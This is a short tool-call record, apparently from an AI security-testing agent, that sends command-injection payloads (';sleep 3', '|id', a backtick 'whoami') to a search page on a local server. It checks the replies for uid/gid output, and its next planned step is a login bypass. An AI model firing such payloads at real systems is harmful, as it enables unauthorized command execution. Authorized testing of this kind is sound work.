# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量测试/search.php命令注入Payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察响应延迟与uid/gid关键字","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:8080","concurrent":3,"keyword":"uid","method":"GET","paths":"/search.php?q=test;sleep+3\n/search.php?q=test|id\n/search.php?q=test%60whoami%60","regexp-match":"(?i)(uid=|gid=|root|www-data|nobody)","timeout":15},"human_readable_thought":"批量测试/search.php命令注入Payload","identifier":"search_cmdi_test","next_movements":[{"id":"attempt_login_bypass","op":"doing"}]}
```

